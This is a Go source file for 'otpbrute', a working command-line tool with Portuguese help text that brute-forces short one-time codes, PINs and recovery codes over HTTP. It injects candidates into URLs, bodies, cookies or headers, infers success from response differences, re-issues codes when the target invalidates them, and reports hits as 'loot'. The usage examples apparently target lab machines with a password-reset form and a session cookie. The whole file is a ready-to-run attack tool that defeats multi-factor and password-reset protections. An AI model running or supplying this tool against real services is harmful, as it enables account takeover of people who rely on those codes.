package main

import (
	"bufio"
	"bytes"
	"context"
	"crypto/rand"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io"
	"math/big"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/signal"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
)

const toolName = "otpbrute"
const versao = "1.0"

const marcador = "FUZZ"

type opcoes struct {
	url        string
	metodo     string
	dados      string
	cookies    string
	headers    []string
	digitos    int
	tamanho    int
	charset    string
	wordlist   string
	inicio     string
	simult     int
	rate       float64
	timeout    time.Duration
	maxETA     time.Duration
	forcar     bool
	pararNo1   bool
	mc, fc     string
	mr, fr     string
	mh         string
	calibra    int
	reissueURL string
	reissueDat string
	reissueMet string
	proxy      string
	jsonFlag   bool
	quieto     bool
}

type cabecalhoLista []string

func (c *cabecalhoLista) String() string { return strings.Join(*c, ", ") }
func (c *cabecalhoLista) Set(v string) error {
	*c = append(*c, v)
	return nil
}

type resposta struct {
	status   int
	tamanho  int
	location string
	corpo    string
	ms       int64
}

const corpoMax = 64 * 1024

type assinatura struct {
	status  int
	tamanho int
	temLoc  bool
}

func (a assinatura) String() string {
	loc := "sem redirect"
	if a.temLoc {
		loc = "com redirect"
	}
	return fmt.Sprintf("status %d, %d bytes, %s", a.status, a.tamanho, loc)
}

func assinar(r resposta) assinatura {
	return assinatura{status: r.status, tamanho: r.tamanho, temLoc: r.location != ""}
}

func (a assinatura) perto(b assinatura) bool {
	if a.status != b.status || a.temLoc != b.temLoc {
		return false
	}
	d := a.tamanho - b.tamanho
	if d < 0 {
		d = -d
	}
	return d <= 32
}

var (
	op        opcoes
	cliente   *http.Client
	lim       *limitador
	reMatch   *regexp.Regexp
	reFilter  *regexp.Regexp
	mcSet     map[int]bool
	fcSet     map[int]bool
	baseAssin assinatura
	temBase   bool
	derrubado atomic.Bool
	achados   int64
	tentadas  int64
	reissues  int64
)

func main() {
	var hdrs cabecalhoLista
	fs := flag.CommandLine
	fs.StringVar(&op.url, "u", "", "")
	fs.StringVar(&op.metodo, "X", "", "")
	fs.StringVar(&op.dados, "d", "", "")
	fs.StringVar(&op.cookies, "b", "", "")
	fs.Var(&hdrs, "H", "")
	fs.IntVar(&op.digitos, "digits", 0, "")
	fs.IntVar(&op.tamanho, "len", 0, "")
	fs.StringVar(&op.charset, "charset", "0123456789", "")
	fs.StringVar(&op.wordlist, "w", "", "")
	fs.StringVar(&op.inicio, "start", "", "")
	fs.IntVar(&op.simult, "c", 30, "")
	fs.Float64Var(&op.rate, "rate", 0, "")
	fs.DurationVar(&op.timeout, "timeout", 10*time.Second, "")
	fs.DurationVar(&op.maxETA, "max-eta", 30*time.Minute, "")
	fs.BoolVar(&op.forcar, "force", false, "")
	fs.BoolVar(&op.pararNo1, "first", true, "")
	fs.StringVar(&op.mc, "mc", "", "")
	fs.StringVar(&op.fc, "fc", "", "")
	fs.StringVar(&op.mr, "mr", "", "")
	fs.StringVar(&op.fr, "fr", "", "")
	fs.StringVar(&op.mh, "mh", "", "")
	fs.IntVar(&op.calibra, "calibrate", 6, "")
	fs.StringVar(&op.reissueURL, "reissue-url", "", "")
	fs.StringVar(&op.reissueDat, "reissue-data", "", "")
	fs.StringVar(&op.reissueMet, "reissue-method", "POST", "")
	fs.StringVar(&op.proxy, "x", "", "")
	fs.BoolVar(&op.jsonFlag, "json", false, "")
	fs.BoolVar(&op.quieto, "q", false, "")
	fs.Usage = uso
	fs.Parse(os.Args[1:])
	op.headers = hdrs

	if op.url == "" {
		erroUso("faltou -u <url>")
	}
	if !strings.Contains(op.url, marcador) && !strings.Contains(op.dados, marcador) &&
		!strings.Contains(op.cookies, marcador) && !strings.Contains(strings.Join(op.headers, " "), marcador) {
		erroUso("nenhum ponto de injeção: a palavra " + marcador + " precisa estar em -u, -d, -b ou -H")
	}
	if op.digitos == 0 && op.tamanho == 0 && op.wordlist == "" {
		op.digitos = 4
	}
	if op.digitos > 0 {
		op.tamanho = op.digitos
		op.charset = "0123456789"
	}
	if op.simult < 1 {
		op.simult = 1
	}
	if op.metodo == "" {
		if op.dados != "" {
			op.metodo = http.MethodPost
		} else {
			op.metodo = http.MethodGet
		}
	}

	jsonOut = op.jsonFlag
	if jsonOut {
		jsonW = bufio.NewWriter(os.Stdout)
		jsonEnc = json.NewEncoder(jsonW)
	}
	emit("begin", evt{"v": 1, "argv": os.Args[1:], "start": time.Now().UTC().Format(time.RFC3339)})
	inicio := time.Now()

	if err := preparar(); err != nil {
		fatal(inicio, err)
	}

	ctx, parar := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer parar()

	codigos, total, err := gerarEspaco()
	if err != nil {
		fatal(inicio, err)
	}

	if err := calibrar(ctx, total); err != nil {
		fatal(inicio, err)
	}

	hits := correr(ctx, codigos, total)

	fim := time.Since(inicio)
	freadas, intervalo := lim.resumo()
	if !op.jsonFlag {
		fmt.Fprintf(os.Stderr, "\n%s: %d tentativa(s) em %s (%.0f req/s), %d acerto(s)\n",
			toolName, atomic.LoadInt64(&tentadas), fim.Round(time.Millisecond),
			float64(atomic.LoadInt64(&tentadas))/fim.Seconds(), len(hits))
		if freadas > 0 {
			fmt.Fprintf(os.Stderr, "%s: o alvo freou %d vez(es); intervalo final %s\n",
				toolName, freadas, intervalo.Round(time.Millisecond))
		}
		if n := atomic.LoadInt64(&reissues); n > 0 {
			fmt.Fprintf(os.Stderr, "%s: o código foi reemitido %d vez(es) durante a corrida\n", toolName, n)
		}
		if len(hits) == 0 && derrubado.Load() {
			fmt.Fprintf(os.Stderr,
				"%s: ATENÇÃO — a assinatura da falha mudou no meio. Nada aqui prova que o código não é brutável;\n"+
					"        prova que o alvo parou de responder como antes. Use -reissue-url para reemitir o código.\n", toolName)
		}
	}
	emit("end", evt{"ok": len(hits) > 0 || !derrubado.Load(), "count": jsonCount(),
		"dur_ms": fim.Milliseconds(), "rate_limited": freadas > 0})
	if jsonW != nil {
		jsonW.Flush()
	}
	if len(hits) == 0 {
		os.Exit(1)
	}
}

func preparar() error {
	tr := &http.Transport{
		Proxy:               http.ProxyFromEnvironment,
		MaxIdleConns:        512,
		MaxIdleConnsPerHost: 512,
		MaxConnsPerHost:     0,
		IdleConnTimeout:     90 * time.Second,
		DisableCompression:  true,
		DialContext:         (&net.Dialer{Timeout: op.timeout, KeepAlive: 30 * time.Second}).DialContext,
	}
	if op.proxy != "" {
		pu, err := url.Parse(op.proxy)
		if err != nil {
			return fmt.Errorf("proxy inválido: %w", err)
		}
		tr.Proxy = http.ProxyURL(pu)
	}
	cliente = &http.Client{
		Transport:     tr,
		Timeout:       op.timeout,
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
	}
	lim = novoLimitador(op.rate)

	var err error
	if op.mr != "" {
		if reMatch, err = regexp.Compile(op.mr); err != nil {
			return fmt.Errorf("-mr inválido: %w", err)
		}
	}
	if op.fr != "" {
		if reFilter, err = regexp.Compile(op.fr); err != nil {
			return fmt.Errorf("-fr inválido: %w", err)
		}
	}
	if mcSet, err = listaCodigos(op.mc); err != nil {
		return fmt.Errorf("-mc inválido: %w", err)
	}
	if fcSet, err = listaCodigos(op.fc); err != nil {
		return fmt.Errorf("-fc inválido: %w", err)
	}
	return nil
}

func listaCodigos(s string) (map[int]bool, error) {
	if s == "" {
		return nil, nil
	}
	m := map[int]bool{}
	for _, p := range strings.Split(s, ",") {
		p = strings.TrimSpace(p)
		if p == "" {
			continue
		}
		if a, b, ok := strings.Cut(p, "-"); ok {
			i, err1 := strconv.Atoi(a)
			j, err2 := strconv.Atoi(b)
			if err1 != nil || err2 != nil || i > j {
				return nil, fmt.Errorf("faixa %q", p)
			}
			for ; i <= j; i++ {
				m[i] = true
			}
			continue
		}
		n, err := strconv.Atoi(p)
		if err != nil {
			return nil, fmt.Errorf("código %q", p)
		}
		m[n] = true
	}
	return m, nil
}

func gerarEspaco() (<-chan string, int64, error) {
	if op.wordlist != "" {
		f, err := os.Open(op.wordlist)
		if err != nil {
			return nil, 0, fmt.Errorf("wordlist: %w", err)
		}
		var n int64
		sc := bufio.NewScanner(f)
		sc.Buffer(make([]byte, 0, 64*1024), 1024*1024)
		for sc.Scan() {
			if strings.TrimSpace(sc.Text()) != "" {
				n++
			}
		}
		f.Close()
		ch := make(chan string, 1024)
		go func() {
			defer close(ch)
			f, err := os.Open(op.wordlist)
			if err != nil {
				return
			}
			defer f.Close()
			sc := bufio.NewScanner(f)
			sc.Buffer(make([]byte, 0, 64*1024), 1024*1024)
			for sc.Scan() {
				w := strings.TrimSpace(sc.Text())
				if w != "" {
					ch <- w
				}
			}
		}()
		return ch, n, nil
	}

	if op.tamanho <= 0 {
		return nil, 0, errors.New("defina -digits, -len ou -w")
	}
	cs := []rune(op.charset)
	if len(cs) == 0 {
		return nil, 0, errors.New("-charset vazio")
	}
	total := big.NewInt(1)
	base := big.NewInt(int64(len(cs)))
	for i := 0; i < op.tamanho; i++ {
		total.Mul(total, base)
	}
	if !total.IsInt64() {
		return nil, 0, fmt.Errorf("espaço grande demais (%s combinações): isto não é exaustão de OTP, é brute de senha — veja -w", total)
	}
	n := total.Int64()

	pular := int64(0)
	if op.inicio != "" {
		pular = indiceDe(op.inicio, cs)
		if pular < 0 {
			return nil, 0, fmt.Errorf("-start %q não pertence ao espaço", op.inicio)
		}
	}

	ch := make(chan string, 4096)
	go func() {
		defer close(ch)
		buf := make([]rune, op.tamanho)
		for i := pular; i < n; i++ {
			v := i
			for p := op.tamanho - 1; p >= 0; p-- {
				buf[p] = cs[v%int64(len(cs))]
				v /= int64(len(cs))
			}
			ch <- string(buf)
		}
	}()
	return ch, n - pular, nil
}

func indiceDe(s string, cs []rune) int64 {
	r := []rune(s)
	if len(r) != op.tamanho {
		return -1
	}
	var idx int64
	for _, c := range r {
		pos := -1
		for i, k := range cs {
			if k == c {
				pos = i
				break
			}
		}
		if pos < 0 {
			return -1
		}
		idx = idx*int64(len(cs)) + int64(pos)
	}
	return idx
}

func calibrar(ctx context.Context, total int64) error {
	if op.calibra <= 0 {
		return nil
	}
	if !op.quieto && !op.jsonFlag {
		fmt.Fprintf(os.Stderr, "%s: calibrando a falha com %d código(s) improvável(is)…\n", toolName, op.calibra)
	}
	var assins []assinatura
	t0 := time.Now()
	for i := 0; i < op.calibra; i++ {
		r, err := tentar(ctx, codigoImprovavel())
		if err != nil {
			return fmt.Errorf("calibração: %w", err)
		}
		assins = append(assins, assinar(r))
	}
	custo := time.Since(t0) / time.Duration(op.calibra)

	primeira := assins[0]
	estavel := true
	for _, a := range assins[1:] {
		if !primeira.perto(a) {
			estavel = false
			break
		}
	}
	if !estavel {
		fmt.Fprintf(os.Stderr,
			"%s: a resposta de falha NÃO é estável (%v). Sem oráculo confiável, declare um com -mc/-mr/-mh.\n",
			toolName, assins)
		if op.mc == "" && op.mr == "" && op.mh == "" {
			return errors.New("resposta de falha instável e nenhum matcher declarado")
		}
	} else {
		baseAssin, temBase = primeira, true
		if !op.quieto && !op.jsonFlag {
			fmt.Fprintf(os.Stderr, "%s: falha = %s\n", toolName, baseAssin)
		}
		emit("log", evt{"msg": "assinatura de falha: " + baseAssin.String()})
	}

	eta := time.Duration(total) * custo / time.Duration(op.simult)
	if op.rate > 0 {
		if e := time.Duration(float64(total)/op.rate) * time.Second; e > eta {
			eta = e
		}
	}
	if !op.quieto && !op.jsonFlag {
		fmt.Fprintf(os.Stderr, "%s: espaço de %d código(s), ~%s por tentativa, %d simultânea(s) → ETA ~%s\n",
			toolName, total, custo.Round(time.Millisecond), op.simult, eta.Round(time.Second))
	}
	emit("finding", evt{
		"ftype": "otp-espaco-pequeno", "sev": sevDoEspaco(total), "title": fmt.Sprintf("%d combinações", total),
		"url":    op.url,
		"detail": fmt.Sprintf("espaço de %d; ~%s por tentativa; ETA ~%s com -c %d", total, custo.Round(time.Millisecond), eta.Round(time.Second), op.simult),
	})
	if eta > op.maxETA && !op.forcar {
		return fmt.Errorf(
			"ETA ~%s passa do teto de %s: %d combinações a ~%s cada.\n"+
				"        Isto deixou de ser exaustão de código curto e virou brute de senha — o playbook manda trocar de frente.\n"+
				"        Se o espaço é justificado mesmo assim, repita com -max-eta %s (ou -force)",
			eta.Round(time.Second), op.maxETA, total, custo.Round(time.Millisecond), (eta + time.Minute).Round(time.Minute))
	}
	return nil
}

func sevDoEspaco(total int64) string {
	switch {
	case total <= 10000:
		return "high"
	case total <= 1000000:
		return "med"
	}
	return "info"
}

func codigoImprovavel() string {
	if op.tamanho > 0 && op.charset != "" {
		cs := []rune(op.charset)
		b := make([]rune, op.tamanho)
		for i := range b {
			n, _ := rand.Int(rand.Reader, big.NewInt(int64(len(cs))))
			b[i] = cs[n.Int64()]
		}
		return string(b)
	}
	n, _ := rand.Int(rand.Reader, big.NewInt(1<<40))
	return "zz" + n.String()
}

func correr(ctx context.Context, codigos <-chan string, total int64) []string {
	var (
		mu   sync.Mutex
		hits []string
		wg   sync.WaitGroup
	)
	ctx, cancelar := context.WithCancel(ctx)
	defer cancelar()

	prog := time.NewTicker(2 * time.Second)
	defer prog.Stop()
	go func() {
		for {
			select {
			case <-ctx.Done():
				return
			case <-prog.C:
				if !op.quieto {
					n := atomic.LoadInt64(&tentadas)
					fmt.Fprintf(os.Stderr, "\r%s: %d/%d (%.0f%%)   ", toolName, n, total, float64(n)*100/float64(total))
				}
			}
		}
	}()

	var forasSeguidos atomic.Int64

	for i := 0; i < op.simult; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for cod := range codigos {
				if ctx.Err() != nil {
					return
				}
				r, err := tentar(ctx, cod)
				if err != nil {
					if ctx.Err() != nil {
						return
					}
					continue
				}
				atomic.AddInt64(&tentadas, 1)

				if !ehCandidato(r) {
					forasSeguidos.Store(0)
					continue
				}
				if forasSeguidos.Add(1) > 20 {
					if derrubado.CompareAndSwap(false, true) {
						fmt.Fprintf(os.Stderr, "\n%s: a assinatura da falha mudou (agora %s). Parando.\n",
							toolName, assinar(r))
						emit("finding", evt{"ftype": "otp-sessao-invalidada", "sev": "info",
							"title": "assinatura da falha mudou no meio da corrida", "url": op.url,
							"detail": fmt.Sprintf("base %s; agora %s após %d tentativas", baseAssin, assinar(r), atomic.LoadInt64(&tentadas))})
						if op.reissueURL != "" {
							if reemitir(ctx) {
								derrubado.Store(false)
								forasSeguidos.Store(0)
								if novo, err := tentar(ctx, codigoImprovavel()); err == nil {
									baseAssin = assinar(novo)
									fmt.Fprintf(os.Stderr, "%s: código reemitido; nova falha = %s\n", toolName, baseAssin)
								}
								continue
							}
						}
						cancelar()
					}
					return
				}

				if !confirmar(ctx, cod, r) {
					continue
				}
				mu.Lock()
				hits = append(hits, cod)
				mu.Unlock()
				atomic.AddInt64(&achados, 1)
				relatar(cod, r)
				if op.pararNo1 {
					cancelar()
					return
				}
			}
		}()
	}
	wg.Wait()
	if !op.quieto && !op.jsonFlag {
		fmt.Fprintf(os.Stderr, "\r%s: %d tentativa(s)            \n", toolName, atomic.LoadInt64(&tentadas))
	}
	return hits
}

func ehCandidato(r resposta) bool {
	if fcSet != nil && fcSet[r.status] {
		return false
	}
	if reFilter != nil && reFilter.MatchString(r.corpo) {
		return false
	}
	declarou := false
	if mcSet != nil {
		declarou = true
		if mcSet[r.status] {
			return true
		}
	}
	if reMatch != nil {
		declarou = true
		if reMatch.MatchString(r.corpo) {
			return true
		}
	}
	if op.mh != "" {
		declarou = true
		if r.location != "" && strings.EqualFold(op.mh, "location") {
			return true
		}
	}
	if declarou {
		return false
	}
	if !temBase {
		return false
	}
	return !baseAssin.perto(assinar(r))
}

func confirmar(ctx context.Context, cod string, primeira resposta) bool {
	r2, err := tentar(ctx, cod)
	if err != nil {
		return false
	}
	if !assinar(r2).perto(assinar(primeira)) {
		emit("log", evt{"lvl": "warn", "msg": "candidato " + cod + " não se repetiu — descartado"})
		return false
	}
	ctrl, err := tentar(ctx, codigoImprovavel())
	if err != nil {
		return false
	}
	if assinar(ctrl).perto(assinar(r2)) {
		emit("log", evt{"lvl": "warn", "msg": "controle negativo respondeu igual ao candidato " + cod + " — não é oráculo"})
		return false
	}
	return true
}

func reemitir(ctx context.Context) bool {
	req, err := montar(ctx, op.reissueMet, op.reissueURL, op.reissueDat)
	if err != nil {
		return false
	}
	resp, err := cliente.Do(req)
	if err != nil {
		return false
	}
	io.Copy(io.Discard, io.LimitReader(resp.Body, corpoMax))
	resp.Body.Close()
	atomic.AddInt64(&reissues, 1)
	emit("log", evt{"msg": "código reemitido em " + op.reissueURL})
	return resp.StatusCode < 500
}

func relatar(cod string, r resposta) {
	linha := fmt.Sprintf("%-12s [Status: %d, Size: %d", cod, r.status, r.tamanho)
	if r.location != "" {
		linha += ", Location: " + r.location
	}
	linha += fmt.Sprintf(", Duration: %dms]", r.ms)
	if op.jsonFlag {
		fmt.Fprintln(os.Stderr, linha)
	} else {
		fmt.Println(linha)
	}
	det := fmt.Sprintf("status %d, %d bytes", r.status, r.tamanho)
	if r.location != "" {
		det += ", Location: " + r.location
	}
	det += "; falha calibrada: " + baseAssin.String()
	emit("finding", evt{"ftype": "otp-brutavel", "sev": "crit", "title": cod, "url": op.url,
		"detail": det, "cmds": []string{comandoDeRepeticao(cod)}})
	emit("loot", evt{"key": "otp", "preview": cod})
	if r.location != "" {
		emit("http", evt{"url": op.url, "status": r.status, "len": r.tamanho, "redirect": r.location, "method": op.metodo})
	}
}

func comandoDeRepeticao(cod string) string {
	var b strings.Builder
	b.WriteString("curl -s -i -X " + op.metodo)
	if op.cookies != "" {
		b.WriteString(" -b '" + strings.ReplaceAll(op.cookies, marcador, cod) + "'")
	}
	for _, h := range op.headers {
		b.WriteString(" -H '" + strings.ReplaceAll(h, marcador, cod) + "'")
	}
	if op.dados != "" {
		b.WriteString(" -d '" + strings.ReplaceAll(op.dados, marcador, cod) + "'")
	}
	b.WriteString(" '" + strings.ReplaceAll(op.url, marcador, cod) + "'")
	return b.String()
}

func montar(ctx context.Context, metodo, alvo, corpo string) (*http.Request, error) {
	var body io.Reader
	if corpo != "" {
		body = strings.NewReader(corpo)
	}
	req, err := http.NewRequestWithContext(ctx, metodo, alvo, body)
	if err != nil {
		return nil, err
	}
	if corpo != "" && req.Header.Get("Content-Type") == "" {
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	}
	req.Header.Set("User-Agent", toolName+"/"+versao)
	return req, nil
}

func tentar(ctx context.Context, cod string) (resposta, error) {
	if err := lim.esperar(ctx); err != nil {
		return resposta{}, err
	}
	alvo := strings.ReplaceAll(op.url, marcador, cod)
	corpo := strings.ReplaceAll(op.dados, marcador, cod)
	req, err := montar(ctx, op.metodo, alvo, corpo)
	if err != nil {
		return resposta{}, err
	}
	if op.cookies != "" {
		req.Header.Set("Cookie", strings.ReplaceAll(op.cookies, marcador, cod))
	}
	for _, h := range op.headers {
		k, v, ok := strings.Cut(strings.ReplaceAll(h, marcador, cod), ":")
		if !ok {
			continue
		}
		req.Header.Set(strings.TrimSpace(k), strings.TrimSpace(v))
	}

	t0 := time.Now()
	resp, err := cliente.Do(req)
	if err != nil {
		return resposta{}, err
	}
	defer resp.Body.Close()
	lim.observar(resp)
	var buf bytes.Buffer
	n, _ := io.Copy(&buf, io.LimitReader(resp.Body, corpoMax))
	io.Copy(io.Discard, resp.Body)
	return resposta{
		status:   resp.StatusCode,
		tamanho:  int(n),
		location: resp.Header.Get("Location"),
		corpo:    buf.String(),
		ms:       time.Since(t0).Milliseconds(),
	}, nil
}

func fatal(inicio time.Time, err error) {
	fmt.Fprintf(os.Stderr, "%s: %v\n", toolName, err)
	emit("end", evt{"ok": false, "count": jsonCount(), "dur_ms": time.Since(inicio).Milliseconds(), "err": err.Error()})
	if jsonW != nil {
		jsonW.Flush()
	}
	os.Exit(2)
}

func erroUso(msg string) {
	fmt.Fprintf(os.Stderr, "%s: %s\n\n", toolName, msg)
	uso()
	os.Exit(2)
}

func uso() {
	fmt.Fprintf(os.Stderr, `otpbrute %s — exaustão de código curto (OTP/PIN/código de recuperação) em HTTP

USO
  otpbrute -u <url> [-d 'code=FUZZ'] [-b 'PHPSESSID=…'] [-digits 4] [opções]

A palavra FUZZ marca onde o código entra: pode estar na URL, no corpo (-d),
no cookie (-b) ou num header (-H). Sem -digits/-len/-w, assume 4 dígitos.

ESPAÇO
  -digits <n>      código numérico de n dígitos (0000…9999)        (padrão: 4)
  -len <n>         comprimento, usado com -charset
  -charset <str>   alfabeto para -len                              (padrão: 0123456789)
  -w <arquivo>     wordlist de códigos, um por linha (ignora -digits/-len)
  -start <cod>     retoma a partir deste código

REQUISIÇÃO
  -X <método>      HTTP                          (padrão: POST se há -d, senão GET)
  -d <dados>       corpo (pode conter FUZZ)
  -b <cookies>     header Cookie pronto
  -H <"K: V">      header extra; repetível
  -x <proxy>       proxy HTTP
  -timeout <dur>   timeout por requisição                          (padrão: 10s)

ORÁCULO (sem nenhum destes, calibra sozinho e usa a diferença contra a falha)
  -mc <lista>      status que contam como acerto (ex.: 302 ou 200,302)
  -fc <lista>      status descartados
  -mr <regex>      corpo casa → acerto
  -fr <regex>      corpo casa → descarta
  -mh location     existir header Location → acerto
  -calibrate <n>   quantos códigos improváveis medir antes         (padrão: 6)

CORRIDA
  -c <n>           tentativas simultâneas                          (padrão: 30)
  -rate <n>        teto de requisições por segundo                 (padrão: 0 = sem teto)
  -first=false     não parar no primeiro acerto
  -max-eta <dur>   recusa a varredura se a conta não fechar        (padrão: 30m)
  -force           dispara mesmo estourando -max-eta
  -reissue-url <u> reemite o código quando o alvo o invalidar
  -reissue-data <d>  corpo do reemissão                            (com -reissue-method, padrão POST)
  -json            NDJSON em stdout (contrato de programas/EVENTOS.md)
  -q               sem barra de progresso

EXEMPLOS
  # código de 4 dígitos no corpo, sessão que pediu a recuperação (máquina 02)
  otpbrute -u http://alvo-i.lab/forgot-password.php -d 'code=FUZZ' \
           -b 'PHPSESSID=0654e7bd609f127427264e237c23aa4d' -mh location -c 40

  # PIN de 6 dígitos numa API JSON, acerto identificado pelo corpo
  otpbrute -u https://alvo/api/verify -X POST -d '{"pin":"FUZZ"}' \
           -H 'Content-Type: application/json' -digits 6 -mr '"ok"\s*:\s*true' -rate 20

SAÍDA
  stdout: uma linha por acerto (ou NDJSON com -json); progresso e avisos no stderr.
  Sai 0 quando achou, 1 quando terminou sem achar, 2 em erro de uso/execução.
`, versao)
}
